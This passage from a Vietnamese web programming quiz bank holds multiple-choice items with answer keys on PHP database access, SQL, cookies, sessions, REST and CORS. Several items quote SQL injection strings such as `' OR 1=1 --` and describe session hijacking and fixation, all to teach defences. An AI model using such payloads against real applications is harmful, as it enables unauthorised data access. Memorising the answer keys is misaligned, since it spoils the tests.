      "q": "Những ưu điểm nào sau đây khiến gói mở rộng `mysqli` (MySQL Improved) được dùng thay thế hoàn toàn cho gói `mysql_*` cũ (đã bị loại bỏ từ PHP 7)? (Chọn nhiều đáp án đúng)",
      "options": [
        "Hỗ trợ cả phong cách lập trình hướng thủ tục (procedural) lẫn hướng đối tượng (object-oriented).",
        "Hỗ trợ Prepared Statements giúp ngăn chặn hiệu quả tấn công SQL Injection.",
        "Cho phép kết nối trực tiếp tới mọi loại CSDL như PostgreSQL, Oracle, SQLite mà không cần đổi driver.",
        "Hỗ trợ Transaction, Multiple Statements và cải thiện hiệu năng bảo mật."
      ],
      "key": [
        0,
        1,
        3
      ],
      "source": "Chapter 5 - PHP and MySQL.pdf",
      "why": "`mysqli` hỗ trợ OOP/procedural, Prepared Statements và Transactions, nhưng chỉ làm việc với MySQL/MariaDB. Nếu muốn trừu tượng hóa đa hệ quản trị CSDL (PostgreSQL, SQLite, Oracle...) thì phải dùng **PDO**."
    },
    {
      "section": "6.3 Prepared Statements & Bảo mật truy vấn",
      "q": "Xét đoạn mã PHP sau:\n```php\n$sql = \"SELECT * FROM user WHERE id = '5' OR 1=1\";\n$res = mysqli_query($conn, $sql);\n```\nKết quả khi thực thi câu truy vấn trên là gì?",
      "options": [
        "Trả về toàn bộ các bản ghi người dùng có trong bảng `user` vì điều kiện `OR 1=1` luôn đúng.",
        "Câu truy vấn thất bại do lỗi cú pháp SQL.",
        "Chỉ trả về an toàn người dùng có `id = 5`.",
        "Xóa toàn bộ dữ liệu trong bảng `user`."
      ],
      "key": [
        0
      ],
      "source": "WebPretype_251F_VNese__official.pdf & Web Security.pdf",
      "why": "Đây là ví dụ kinh điển của SQL Injection: biểu thức `WHERE id = '5' OR 1=1` luôn định trị thành `TRUE` cho mọi dòng trong bảng `user`."
    },
    {
      "section": "6.3 Prepared Statements & Bảo mật truy vấn",
      "q": "Trong PHP MySQLi, đoạn mã Prepared Statement nào dưới đây là ĐÚNG để truy vấn sản phẩm theo tên (`string`) và giá tối đa (`double`) một cách an toàn?",
      "options": [
        "`$conn->query(\"SELECT * FROM products WHERE name = ?\", [$name]);`",
        "`$stmt = $conn->prepare(\"SELECT * FROM products WHERE name = ? AND price <= ?\"); $stmt->bind_param(\"sd\", $name, $maxPrice); $stmt->execute();`",
        "`$stmt = $conn->bind_param(\"sd\", $name, $maxPrice); $stmt->prepare(\"SELECT * FROM products\");`",
        "`$stmt = $conn->prepare(\"SELECT * FROM products WHERE name = '$name' AND price <= $maxPrice\"); $stmt->execute();`"
      ],
      "key": [
        1
      ],
      "source": "Chapter 5 - PHP and MySQL.pdf & Web Security.pdf",
      "why": "Trong MySQLi Prepared Statement, ta dùng placeholder `?`, gọi `prepare()`, rồi `bind_param(\"sd\", ...)` (`s` = string, `d` = double, `i` = integer, `b` = blob), sau đó gọi `execute()`."
    },
    {
      "section": "6.3 Prepared Statements & Bảo mật truy vấn",
      "q": "Tại sao **Prepared Statements** (câu lệnh chuẩn bị trước có tham số hóa) ngăn chặn triệt để tấn công SQL Injection?",
      "options": [
        "Vì Prepared Statements tự động mã hóa toàn bộ cơ sở dữ liệu bằng AES-256.",
        "Vì Prepared Statements không cho phép người dùng nhập ký tự chữ cái.",
        "Vì Prepared Statements tự động chặn tất cả các yêu cầu HTTP gửi bằng phương thức `POST`.",
        "Vì cấu trúc câu lệnh SQL được biên dịch tách biệt với dữ liệu tham số; dữ liệu người dùng truyền vào luôn được xử lý thuần túy như giá trị (literal), không bao giờ được phân tích thành mã lệnh SQL."
      ],
      "key": [
        3
      ],
      "source": "Chapter 5 - PHP and MySQL.pdf & Web Security.pdf",
      "why": "Cơ chế tách biệt mã lệnh (code/query plan) và dữ liệu (data/parameters) khiến chuỗi độc hại như `' OR 1=1 --` chỉ bị đối chiếu như một chuỗi ký tự thông thường, không thể làm thay đổi cú pháp SQL."
    },
    {
      "section": "6.3 Prepared Statements & Bảo mật truy vấn",
      "q": "So sánh **MySQLi** và **PDO (PHP Data Objects)** khi xây dựng ứng dụng web PHP, những phát biểu nào sau đây là ĐÚNG? (Chọn nhiều đáp án đúng)",
      "options": [
        "Cả MySQLi và PDO đều hỗ trợ Prepared Statements để chống SQL Injection.",
        "PDO hỗ trợ nhiều hệ quản trị CSDL khác nhau (MySQL, PostgreSQL, SQLite, SQL Server...), trong khi MySQLi chỉ dành riêng cho MySQL/MariaDB.",
        "PDO hỗ trợ tham số đặt tên (named parameters như `:email`), trong khi MySQLi chỉ dùng placeholder dấu chấm hỏi (`?`).",
        "MySQLi không thể hoạt động trong PHP 8."
      ],
      "key": [
        0,
        1,
        2
      ],
      "source": "Chapter 5 - PHP and MySQL.pdf & Note.txt",
      "why": "Cả hai đều được hỗ trợ tốt trên PHP 8 và đều có Prepared Statements; PDO đa năng hơn (nhiều DBMS + named parameters), còn MySQLi nhẹ và chuyên biệt cho MySQL (rất phổ biến trong bài tập/đề thi CO3049)."
    },
    {
      "section": "6.1 Bài tập nâng cao · Prepared Statements trong MySQLi/PDO",
      "q": "Vì sao Prepared Statements (`$stmt = $conn->prepare('SELECT * FROM users WHERE email = ?'); $stmt->bind_param('s', $email);`) ngăn chặn được SQL Injection hiệu quả hơn việc tự dùng `str_replace(\"'\", \"\", $email)`?",
      "options": [
        "Vì Prepared Statements tự động mã hóa toàn bộ cơ sở dữ liệu bằng AES-256 trước khi truy vấn.",
        "Vì cấu trúc câu lệnh SQL được biên dịch (parse/compile) trước với các placeholder `?`, còn dữ liệu người dùng được truyền riêng ở bước `execute` và luôn được DBMS xử lý như giá trị literal, không bao giờ bị hiểu là cú pháp SQL.",
        "Vì `bind_param('s', ...)` chỉ cho phép chuỗi chứa ký tự chữ cái `a-z`.",
        "Vì Prepared Statements chặn hoàn toàn mọi kết nối HTTP chứa ký tự đặc biệt trước khi vào PHP."
      ],
      "key": [
        1
      ],
      "source": "CO3049 · Bài tập nâng cao · Chương 6",
      "why": "Prepared Statements tách biệt hoàn toàn mã lệnh (code/query plan) và dữ liệu (data/parameters). Dù `$email` chứa `' OR '1'='1`, MySQL vẫn chỉ tìm bản ghi có cột `email` khớp đúng chuỗi đó chứ không thay đổi cây cú pháp SQL. Trong khi đó, `str_replace` dễ bị bypass (ví dụ ở cột số không có dấu nháy hoặc encoding tricks).",
      "level": "advanced"
    },
    {
      "section": "6.2 Bài tập nâng cao · SQL LEFT JOIN & HAVING Debugging",
      "q": "Cần liệt kê TẤT CẢ khách hàng (kể cả người chưa có đơn hàng nào trong năm 2025) kèm số lượng đơn hàng năm 2025 của họ. Một lập trình viên viết:\n```sql\nSELECT c.id, c.name, COUNT(o.id) AS total_orders\nFROM customers c\nLEFT JOIN orders o ON c.id = o.customer_id\nWHERE o.order_year = 2025\nGROUP BY c.id, c.name;\n```\nLỗi logic của truy vấn này là gì và cách sửa đúng?",
      "options": [
        "Lỗi do dùng `COUNT(o.id)` thay vì `COUNT(*)`, cần đổi thành `COUNT(*)`.",
        "Điều kiện `WHERE o.order_year = 2025` lọc bỏ các dòng có `o.order_year IS NULL`, vô tình biến `LEFT JOIN` thành `INNER JOIN` và làm mất khách hàng không có đơn năm 2025. Cần chuyển `AND o.order_year = 2025` lên mệnh đề `ON` của `LEFT JOIN`.",
        "Cần đổi `WHERE o.order_year = 2025` thành `HAVING o.order_year = 2025` thì sẽ giữ lại được khách hàng có 0 đơn.",
        "MySQL không hỗ trợ `GROUP BY` đi kèm với `LEFT JOIN`."
      ],
      "key": [
        1
      ],
      "source": "CO3049 · Bài tập nâng cao · Chương 6",
      "why": "Mệnh đề `WHERE` chạy sau `LEFT JOIN`. Với khách hàng chưa có đơn, các cột của bảng `orders` mang giá trị `NULL`; biểu thức `NULL = 2025` cho kết quả UNKNOWN nên dòng bị loại. Đưa `AND o.order_year = 2025` vào `ON` giúp giữ lại toàn bộ khách hàng và `COUNT(o.id)` trả về `0` cho người không có đơn.",
      "level": "advanced"
    },
    {
      "section": "6.3 Bài tập nâng cao · N+1 Query & Composite Index",
      "q": "Trang danh sách sản phẩm hiển thị 100 sản phẩm kèm tên danh mục. Code hiện tại chạy 1 câu `SELECT * FROM products LIMIT 100`, sau đó trong vòng lặp `foreach` chạy `SELECT name FROM categories WHERE id = ?` cho từng sản phẩm. Đồng thời bảng `orders` có composite index `INDEX idx_user_status_date (user_id, status, created_at)`. Những nhận định nào sau đây là ĐÚNG? (Chọn tất cả đáp án đúng)",
      "options": [
        "Trang sản phẩm đang mắc lỗi N+1 Query (tổng 101 truy vấn); nên sửa thành 1 truy vấn `JOIN` hoặc 2 truy vấn dùng `WHERE id IN (...)`.",
        "Truy vấn `WHERE user_id = 5 AND status = 'PAID'` tận dụng được `idx_user_status_date` theo quy tắc tiền tố trái nhất (Leftmost Prefix Rule).",
        "Truy vấn chỉ lọc `WHERE status = 'PAID' AND created_at > '2025-01-01'` (không có `user_id`) vẫn sử dụng tối ưu B-Tree range lookup của `idx_user_status_date`.",
        "Đánh index trên mọi cột của bảng luôn giúp tăng tốc cả đọc (`SELECT`) lẫn ghi (`INSERT`/`UPDATE`/`DELETE`)."
      ],
      "key": [
        0,
        1
      ],
      "source": "CO3049 · Bài tập nâng cao · Chương 6",
      "why": "Vòng lặp gọi query theo từng phần tử gây N+1 Query làm tăng độ trễ mạng/DB; gộp bằng `JOIN` hoặc `IN (...)` giảm còn 1–2 query. Theo Leftmost Prefix Rule của B-Tree composite index `(user_id, status, created_at)`, điều kiện có `user_id` (và `status`) dùng tốt index, còn bỏ qua cột đầu `user_id` sẽ không tận dụng được B-Tree lookup thông thường. Ngoài ra, quá nhiều index làm chậm `INSERT/UPDATE/DELETE` và tốn dung lượng.",
      "level": "advanced"
    },
    {
      "section": "6.4 Bài tập nâng cao · Transaction & Race Condition khi Checkout",
      "q": "Trong đợt flash sale, sản phẩm chỉ còn `stock = 1`. Hai người dùng bấm mua cùng lúc. Code PHP thực hiện:\n1) `SELECT stock FROM products WHERE id = 10` (cả hai đều đọc được `1`)\n2) Nếu `stock >= 1`, chạy `UPDATE products SET stock = stock - 1 WHERE id = 10` và `INSERT INTO orders ...`\nHậu quả `stock` bị âm (`-1`) và bán quá số lượng (overselling). Giải pháp đúng trong MySQL (InnoDB) là gì?",
      "options": [
        "Chuyển bảng sang engine `MyISAM` vì `MyISAM` hỗ trợ `ROLLBACK` tự động khi số âm.",
        "Gói trong Transaction (`BEGIN ... COMMIT`), dùng khóa bi quan `SELECT stock FROM products WHERE id = 10 FOR UPDATE` (hoặc atomic update `UPDATE products SET stock = stock - 1 WHERE id = 10 AND stock >= 1` rồi kiểm tra `affected_rows === 1`), nếu thất bại thì `ROLLBACK`.",
        "Chỉ cần thêm `sleep(1)` giữa bước `SELECT` và `UPDATE` để hai request không đụng nhau.",
        "Đặt `session_start()` ở đầu file là đủ để khóa bảng `products` giữa các người dùng khác nhau."
      ],
      "key": [
        1
      ],
      "source": "CO3049 · Bài tập nâng cao · Chương 6",
      "why": "Đây là lỗi Race Condition (Time-of-Check to Time-of-Use). Để đảm bảo tính nguyên tử và cô lập trong InnoDB, cần dùng Transaction kết hợp row-level exclusive lock (`SELECT ... FOR UPDATE`) hoặc cập nhật có điều kiện (`WHERE id = 10 AND stock >= 1`) và kiểm tra số dòng bị ảnh hưởng, nếu không đủ hàng thì `ROLLBACK`.",
      "level": "advanced"
    },
    {
      "section": "7.1 HTTP Cookies & Web Storage",
      "q": "Cách nào sau đây là ĐÚNG để xóa một cookie có tên `\"user\"` đã được thiết lập trước đó trong PHP?",
      "options": [
        "`$_COOKIE['user'] = null;`",
        "`unset($_COOKIE['user']);`",
        "`setcookie('user', '', time() - 3600);`",
        "`delete_cookie('user');`"
      ],
      "key": [
        2
      ],
      "source": "WebPretype_251F_VNese__official.pdf & Chapter 7 - Cookies and Sessions.pdf",
      "why": "HTTP không có header riêng để xóa cookie (Note.txt Day 11). Muốn xóa cookie trên trình duyệt, server phải gửi lại `setcookie()` với cùng tên (và path/domain) kèm thời điểm hết hạn ở quá khứ như `time() - 3600`. `unset($_COOKIE['user'])` chỉ xóa biến trong bộ nhớ PHP của request hiện tại."
    },
    {
      "section": "7.1 HTTP Cookies & Web Storage",
      "q": "Tại sao hàm `setcookie()` và `session_start()` trong PHP phải được gọi **trước** khi có bất kỳ nội dung HTML hoặc khoảng trắng nào được xuất ra trình duyệt?",
      "options": [
        "Vì giao thức TCP chỉ cho phép gửi 1 gói tin duy nhất cho mỗi trang web.",
        "Vì cả hai đều cần gửi thông tin qua phần **HTTP Response Header** (`Set-Cookie`); một khi nội dung body đã bắt đầu gửi đi thì không thể sửa đổi HTTP Header nữa (lỗi *headers already sent*).",
        "Vì trình duyệt không thể hiển thị HTML nếu không có cookie đứng trước thẻ `<!DOCTYPE html>`.",
        "Vì PHP tự động xóa toàn bộ biến nếu đặt `setcookie()` ở giữa tệp."
      ],
      "key": [
        1
      ],
      "source": "Chapter 7 - Cookies and Sessions.pdf & Note.txt",
      "why": "Trong giao thức HTTP, Header luôn phải truyền trước Body. Nếu đã `echo` HTML hay có ký tự trắng trước `<?php`, PHP đã gửi header nên gọi `setcookie()`/`session_start()` sẽ báo lỗi `Cannot modify header information - headers already sent`."
    },
    {
      "section": "7.1 HTTP Cookies & Web Storage",
      "q": "Trong cấu hình bảo mật Cookie, ba cờ (flags) `HttpOnly`, `Secure` và `SameSite` có tác dụng tương ứng là gì?",
      "options": [
        "`HttpOnly` xóa cookie ngay khi đóng tab; `Secure` lưu cookie vào MySQL; `SameSite` chỉ hoạt động trên trình duyệt Firefox.",
        "Cả ba cờ đều chỉ có tác dụng nén kích thước cookie.",
        "`HttpOnly` chặn JavaScript (`document.cookie`) đọc cookie (giảm rủi ro XSS đánh cắp phiên); `Secure` chỉ gửi cookie qua HTTPS; `SameSite` kiểm soát việc gửi cookie trong yêu cầu liên miền (chống CSRF).",
        "`HttpOnly` buộc trình duyệt chỉ dùng HTTP thường không mã hóa; `Secure` cho phép JavaScript đọc cookie; `SameSite` tăng dung lượng cookie lên 5MB."
      ],
      "key": [
        2
      ],
      "source": "Chapter 7 - Cookies and Sessions.pdf & Web Security.pdf",
      "why": "Bộ ba `HttpOnly` (chống JS đọc cookie khi dính XSS), `Secure` (chỉ gửi qua HTTPS), `SameSite=Lax/Strict` (chống CSRF) là chuẩn bảo mật cookie quan trọng trong ứng dụng web."
    },
    {
      "section": "7.1 HTTP Cookies & Web Storage",
      "q": "So sánh **HTTP Cookie**, **localStorage**, **sessionStorage** và **IndexedDB** phía trình duyệt, những phát biểu nào sau đây là ĐÚNG? (Chọn nhiều đáp án đúng)",
      "options": [
        "HTTP Cookie có dung lượng rất nhỏ (~4KB) và tự động được đính kèm gửi lên server trong mỗi HTTP Request cùng domain/path.",
        "`localStorage` lưu dữ liệu dạng key–value với dung lượng lớn hơn nhiều (~5–10MB), tồn tại bền vững ngay cả khi đóng trình duyệt và không tự gửi kèm HTTP Request.",
        "`sessionStorage` chỉ tồn tại trong phạm vi một tab/cửa sổ trình duyệt và bị xóa khi đóng tab đó.",
        "`localStorage` luôn tự động đính kèm toàn bộ dữ liệu vào HTTP Request Header gửi lên server giống hệt Cookie."
      ],
      "key": [
        0,
        1,
        2
      ],
      "source": "Chapter 7 - Cookies and Sessions.pdf & Note.txt",
      "why": "Cookie dung lượng nhỏ (~4KB) và tự động gửi kèm mỗi HTTP Request. `localStorage` (~5–10MB, bền vững) và `sessionStorage` (mất khi đóng tab) hoàn toàn lưu cục bộ trên trình duyệt, KHÔNG tự động gửi lên server."
    },
    {
      "section": "7.2 PHP Sessions",
      "q": "Theo mặc định trong PHP, dữ liệu lưu trong mảng siêu toàn cục `$_SESSION` được lưu trữ ở đâu?",
      "options": [
        "Trên máy chủ (server), thường nằm trong các tệp tạm ở thư mục cấu hình bởi `session.save_path`.",
        "Tự động lưu trong một bảng cố định của cơ sở dữ liệu MySQL.",
        "Trong `localStorage` của trình duyệt người dùng.",
        "Nằm hoàn toàn bên trong URL của trình duyệt."
      ],
      "key": [
        0
      ],
      "source": "WebPretype_251F_VNese__official.pdf & Chapter 7 - Cookies and Sessions.pdf",
      "why": "Dữ liệu `$_SESSION` được lưu phía server (mặc định là các tệp tin tạm); phía trình duyệt chỉ giữ mã định danh phiên (Session ID — mặc định là cookie `PHPSESSID`)."
    },
    {
      "section": "7.2 PHP Sessions",
      "q": "Cơ chế phối hợp giữa **Session** và **Cookie** trong PHP diễn ra như thế nào?",
      "options": [
        "Trình duyệt tự sinh dữ liệu `$_SESSION` bằng JavaScript rồi tải lên server.",
        "Session không bao giờ sử dụng Cookie dưới bất kỳ hình thức nào.",
        "Khi `session_start()` chạy lần đầu, server sinh một mã phiên duy nhất (`PHPSESSID`), tạo vùng lưu trữ dữ liệu trên server và gửi `PHPSESSID` về trình duyệt qua Cookie; các request sau trình duyệt gửi lại `PHPSESSID` để server nạp đúng `$_SESSION`.",
        "Server gửi toàn bộ mảng `$_SESSION` (kể cả mật khẩu và quyền admin) sang lưu trực tiếp trong Cookie của trình duyệt."
      ],
      "key": [
        2
      ],
      "source": "Chapter 7 - Cookies and Sessions.pdf & Note.txt",
      "why": "Cookies và Session phối hợp chặt chẽ: Cookie chỉ mang khóa định danh `PHPSESSID` nhẹ và khó đoán, còn dữ liệu phiên nhạy cảm nằm an toàn trên server."
    },
    {
      "section": "7.2 PHP Sessions",
      "q": "Khi người dùng bấm \"Đăng xuất\" (Logout) trong ứng dụng PHP, những thao tác nào nên thực hiện để hủy phiên làm việc một cách triệt để và an toàn? (Chọn nhiều đáp án đúng)",
      "options": [
        "Gọi `session_destroy()` để hủy tệp/dữ liệu phiên trên máy chủ.",
        "Hết hạn cookie phiên (`PHPSESSID`) trên trình duyệt bằng `setcookie()` với thời gian quá khứ.",
        "Gọi `session_start()` trước rồi xóa dữ liệu biến phiên bằng `$_SESSION = [];` hoặc `session_unset()`.",
        "Chỉ cần đóng thẻ `<?php ?>` là toàn bộ phiên tự động bị xóa vĩnh viễn ngay lập tức."
      ],
      "key": [
        0,
        1,
        2
      ],
      "source": "Chapter 7 - Cookies and Sessions.pdf",
      "why": "Đăng xuất an toàn cần xóa biến `$_SESSION`, hủy dữ liệu phiên trên server (`session_destroy()`) và xóa cookie `PHPSESSID` phía trình duyệt."
    },
    {
      "section": "7.2 PHP Sessions",
      "q": "Trong trường hợp kẻ tấn công đánh cắp được cookie `PHPSESSID` hợp lệ của nạn nhân (ví dụ qua mạng Wi-Fi không mã hóa hoặc XSS) rồi chép sang trình duyệt của mình để truy cập hệ thống, cuộc tấn công này gọi là gì và biện pháp phòng chống hiệu quả gồm những gì? (Chọn nhiều đáp án đúng)",
      "options": [
        "Sử dụng HTTPS toàn trang kèm cờ cookie `Secure` và `HttpOnly`.",
        "Gọi `session_regenerate_id(true)` ngay sau khi người dùng đăng nhập thành công (chống Session Fixation).",
        "Đây là tấn công **Session Hijacking** (chiếm đoạt phiên).",
        "Lưu mật khẩu người dùng dưới dạng văn bản rõ trong `localStorage`."
      ],
      "key": [
        0,
        1,
        2
      ],
      "source": "Chapter 7 - Cookies and Sessions.pdf & Note.txt & Web Security.pdf",
      "why": "Note.txt (Day 11) đề cập trực tiếp tình huống sao chép cookie phiên sang máy khác (Session Hijacking). Phòng chống bằng HTTPS + `Secure` + `HttpOnly` + `session_regenerate_id(true)` khi thay đổi mức đặc quyền."
    },
    {
      "section": "7.3 Web Services, RESTful API & JSON",
      "q": "Theo bài giảng Chương 8 (Web Services), đặc điểm cốt lõi phân biệt kiến trúc **REST** với **SOAP** là gì?",
      "options": [
        "SOAP không thể chạy trên giao thức HTTP.",
        "REST khai thác trực tiếp các phương thức chuẩn của HTTP (`GET`, `POST`, `PUT`, `DELETE`) trên các tài nguyên định danh bằng URI và thường truyền dữ liệu JSON/XML gọn nhẹ; còn SOAP là giao thức đóng gói bắt buộc bằng XML envelope nặng hơn, có thể định nghĩa phương thức riêng độc lập HTTP.",
        "REST không hỗ trợ mã trạng thái HTTP (status codes).",
        "REST chỉ truyền được dữ liệu XML, còn SOAP chỉ truyền được dữ liệu JSON."
      ],
      "key": [
        1
      ],
      "source": "Chapter 8 - Web Services.pdf",
      "why": "Slide Chapter 8 nêu rõ: SOAP dùng lớp bọc XML (XML wrapper) phức tạp, nhiều overhead; REST tận dụng tối đa ngữ nghĩa URL tài nguyên và HTTP methods/status codes, gọn nhẹ hơn."
    },
    {
      "section": "7.3 Web Services, RESTful API & JSON",
      "q": "Trong thiết kế RESTful API, ghép nối phương thức HTTP nào sau đây đúng với ý nghĩa chuẩn và tính **lũy đẳng** (Idempotent — gọi lặp lại nhiều lần cho cùng kết quả trạng thái trên server)?",
      "options": [
        "`POST` là phương thức lũy đẳng, còn `GET` không lũy đẳng.",
        "`GET` (đọc), `PUT` (thay thế/cập nhật toàn phần), `DELETE` (xóa) là các phương thức lũy đẳng; `POST` (tạo mới) KHÔNG lũy đẳng.",
        "Chỉ có `DELETE` là lũy đẳng, còn `GET` và `PUT` thì không.",
        "Tất cả các phương thức HTTP đều không lũy đẳng."
      ],
      "key": [
        1
      ],
      "source": "Chapter 8 - Web Services.pdf",
      "why": "Gọi `GET`, `PUT /products/10` hay `DELETE /products/10` nhiều lần đều để lại cùng một trạng thái tài nguyên trên server (idempotent); gọi `POST /products` nhiều lần sẽ tạo ra nhiều bản ghi mới."
    },
    {
      "section": "7.3 Web Services, RESTful API & JSON",
      "q": "Ý nghĩa của các nhóm mã trạng thái HTTP (HTTP Status Codes) nào sau đây là ĐÚNG? (Chọn nhiều đáp án đúng)",
      "options": [
        "`2xx` (Thành công): ví dụ `200 OK`, `201 Created`, `204 No Content`.",
        "`5xx` (Lỗi phía Client do nhập sai mật khẩu): ví dụ `500 Internal Server Error`.",
        "`3xx` (Chuyển hướng): ví dụ `301 Moved Permanently`, `302 Found`.",
        "`4xx` (Lỗi phía Client): ví dụ `401 Unauthorized`, `403 Forbidden`, `404 Not Found`."
      ],
      "key": [
        0,
        2,
        3
      ],
      "source": "Chapter 8 - Web Services.pdf",
      "why": "`2xx` là thành công, `3xx` là chuyển hướng, `4xx` là lỗi từ phía Client, còn `5xx` (500, 502, 503...) là **lỗi phía Server**, không phải lỗi phía Client."
    },
    {
      "section": "7.3 Web Services, RESTful API & JSON",
      "q": "Trong PHP, để chuyển một mảng kết hợp `$data = ['status' => 'ok', 'count' => 5]` thành chuỗi JSON gửi về cho client và ngược lại giải mã một chuỗi JSON thành mảng kết hợp PHP, ta dùng cặp hàm nào?",
      "options": [
        "`serialize_json($data)` và `unserialize_json($jsonStr)`",
        "`encode_json($data)` và `decode_json($jsonStr, false)`",
        "`json_stringify($data)` và `json_parse($jsonStr)`",
        "`json_encode($data)` và `json_decode($jsonStr, true)`"
      ],
      "key": [
        3
      ],
      "source": "Chapter 8 - Web Services.pdf",
      "why": "PHP dùng `json_encode()` để mã hóa sang JSON và `json_decode($str, true)` (tham số thứ hai `true` để trả về mảng kết hợp thay vì `stdClass` object)."
    },
    {
      "section": "7.3 Web Services, RESTful API & JSON",
      "q": "Khi một ứng dụng web chạy ở `https://app.example.com` dùng JavaScript `fetch()` gọi API tại `https://api.other.com` và gặp lỗi **CORS (Cross-Origin Resource Sharing)**, nguyên nhân và cách khắc phục chuẩn là gì?",
      "options": [
        "Do chính sách **Same-Origin Policy (SOP)** của trình duyệt chặn đọc phản hồi khác nguồn (khác scheme, host hoặc port); máy chủ API cần trả về header phù hợp như `Access-Control-Allow-Origin`.",
        "Cách khắc phục duy nhất là yêu cầu người dùng tắt tường lửa Windows.",
        "Do trình duyệt không hỗ trợ định dạng JSON khi gọi khác tên miền.",
        "Do máy chủ API không có chứng chỉ SSL."
      ],
      "key": [
        0
      ],
      "source": "Chapter 8 - Web Services.pdf & Web Security.pdf",
      "why": "CORS là cơ chế dựa trên HTTP Header (`Access-Control-Allow-Origin`, `Access-Control-Allow-Methods`...) do server cấu hình để nới lỏng có kiểm soát chính sách Same-Origin Policy của trình duyệt."
    },
    {
      "section": "7.1 Bài tập nâng cao · Cookie Security Flags",
      "q": "Khi thiết lập Session Cookie `PHPSESSID` cho ứng dụng ngân hàng trực tuyến chạy trên HTTPS, những khẳng định nào sau đây về các cờ Cookie là ĐÚNG? (Chọn tất cả đáp án đúng)",
      "options": [
        "`HttpOnly` ngăn JavaScript phía client đọc cookie qua `document.cookie`, giúp giảm thiểu rủi ro đánh cắp phiên khi trang bị XSS.",
        "`Secure` đảm bảo trình duyệt chỉ gửi cookie qua kết nối mã hóa HTTPS, không gửi qua HTTP thuần.",
        "`SameSite=Lax` (hoặc `Strict`) giúp hạn chế trình duyệt tự động đính kèm cookie trong các yêu cầu POST cross-site, góp phần chống CSRF.",
        "Đặt `SameSite=None` có thể hoạt động trên các trình duyệt hiện đại mà không cần cờ `Secure`."
      ],
      "key": [
        0,
        1,
        2
      ],
      "source": "CO3049 · Bài tập nâng cao · Chương 7",
      "why": "`HttpOnly` chặn truy cập từ `document.cookie`; `Secure` bắt buộc HTTPS; `SameSite=Lax/Strict` chặn gửi cookie trong các request cross-site (đặc biệt POST/AJAX), giảm thiểu CSRF. Trình duyệt hiện đại từ chối cookie có `SameSite=None` nếu thiếu thuộc tính `Secure`.",
      "level": "advanced"
    },
    {
      "section": "7.2 Bài tập nâng cao · Session Fixation & Regeneration",
      "q": "Kẻ tấn công dụ nạn nhân mở link hoặc cài sẵn `PHPSESSID=attacker_fixed_id` vào trình duyệt nạn nhân trước khi nạn nhân đăng nhập. Sau khi nạn nhân đăng nhập thành công, kẻ tấn công dùng lại `PHPSESSID=attacker_fixed_id` để chiếm quyền tài khoản. Đây là tấn công gì và dòng code PHP nào phòng chống trực tiếp?",
      "options": [
        "Tấn công Session Fixation; cần gọi `session_regenerate_id(true);` ngay sau khi xác thực đăng nhập thành công để cấp Session ID mới và xóa session cũ.",
        "Tấn công Clickjacking; cần gọi `session_destroy();` trước khi kiểm tra mật khẩu.",
        "Tấn công Buffer Overflow; cần lưu mật khẩu người dùng trực tiếp vào `$_COOKIE`.",
        "Tấn công DNS Spoofing; cần gọi `session_write_close();` ở đầu trang đăng nhập."
      ],
      "key": [
        0
      ],
      "source": "CO3049 · Bài tập nâng cao · Chương 7",
      "why": "Session Fixation xảy ra khi ứng dụng giữ nguyên Session ID cũ trước và sau khi nâng cấp đặc quyền (đăng nhập). Gọi `session_regenerate_id(true)` ngay khi đăng nhập thành công sẽ tạo ID phiên ngẫu nhiên mới và hủy file phiên cũ (`$delete_old_session = true`), vô hiệu hóa ID mà kẻ tấn công nắm giữ.",
      "level": "advanced"
    },
    {
      "section": "7.3 Bài tập nâng cao · CORS Preflight & Credentials",
      "q": "Frontend tại `https://app.example.com` gọi `fetch('https://api.example.com/me', { method: 'PUT', credentials: 'include', headers: { 'Authorization': 'Bearer xxx', 'Content-Type': 'application/json' } })`. Backend trả về `Access-Control-Allow-Origin: *` và `Access-Control-Allow-Credentials: true`. Kết quả trên trình duyệt là gì?",
      "options": [
        "Request thành công vì `*` cho phép mọi domain kể cả khi có `credentials: 'include'`.",
        "Trình duyệt gửi preflight `OPTIONS` trước, nhưng sau đó CHẶN response và báo lỗi CORS vì đặc tả CORS cấm dùng wildcard `*` cho `Access-Control-Allow-Origin` khi `Access-Control-Allow-Credentials: true`; server phải trả về đúng origin cụ thể `https://app.example.com` (kèm `Vary: Origin`).",
        "Trình duyệt bỏ qua preflight `OPTIONS` vì `PUT` là simple request.",
        "Lỗi xảy ra do `Authorization` không được phép dùng trong `fetch()`."
      ],
      "key": [
        1
      ],
      "source": "CO3049 · Bài tập nâng cao · Chương 7",
      "why": "Method `PUT`, header `Authorization` và `Content-Type: application/json` đều kích hoạt CORS preflight (`OPTIONS`). Đồng thời, khi `credentials: 'include'` (`Access-Control-Allow-Credentials: true`), trình duyệt bắt buộc `Access-Control-Allow-Origin` phải là origin cụ thể (ví dụ `https://app.example.com`), tuyệt đối không được dùng `*`.",
      "level": "advanced"
    },
    {
      "section": "8.1 Kiến trúc PHP MVC & URL Rewrite",
      "q": "Trong mẫu kiến trúc **MVC (Model – View – Controller)** của ứng dụng web PHP, vai trò của từng thành phần được phân tách như thế nào?",
      "options": [
        "**Controller** thay thế hoàn toàn máy chủ Apache; **Model** chạy bằng JavaScript trên trình duyệt.",
        "**Model** quản lý dữ liệu và nghiệp vụ (tương tác CSDL); **View** chịu trách nhiệm trình bày giao diện hiển thị cho người dùng; **Controller** tiếp nhận yêu cầu, điều phối Model xử lý và chọn View để trả kết quả.",
        "**View** trực tiếp chạy truy vấn SQL; **Model** định dạng CSS; **Controller** chỉ lưu trữ ảnh tĩnh.",
        "**Model** chỉ dùng cho trang quản trị, còn **View** chỉ dùng cho trang khách."
      ],
      "key": [
        1
      ],
      "source": "PHP-MVC.pdf",
      "why": "Slide `PHP-MVC.pdf` nêu rõ tách biệt mối quan tâm (Separation of Concerns): Model quản lý dữ liệu, View trình bày giao diện, Controller nhận input và điều phối luồng giữa Model và View (qua điểm vào `index.php`)."
    },
    {
      "section": "8.1 Kiến trúc PHP MVC & URL Rewrite",
      "q": "Chức năng chính của tệp `.htaccess` trên máy chủ web Apache là gì?",
      "options": [
        "Ghi nhật ký toàn bộ mật khẩu người dùng đăng nhập vào website.",
        "Lưu trữ hình ảnh, tệp CSS và mã nguồn JavaScript của website.",
        "Cấu hình các thiết lập máy chủ ở cấp thư mục (như điều hướng URL Rewrite với `mod_rewrite`, chuyển hướng 301, kiểm soát truy cập, trang lỗi tùy chỉnh).",
        "Lưu trữ bảng dữ liệu và khóa ngoại của cơ sở dữ liệu MySQL."
      ],
      "key": [
        2
      ],
      "source": "WebPretype_251F_VNese__official.pdf & PHP-MVC.pdf",
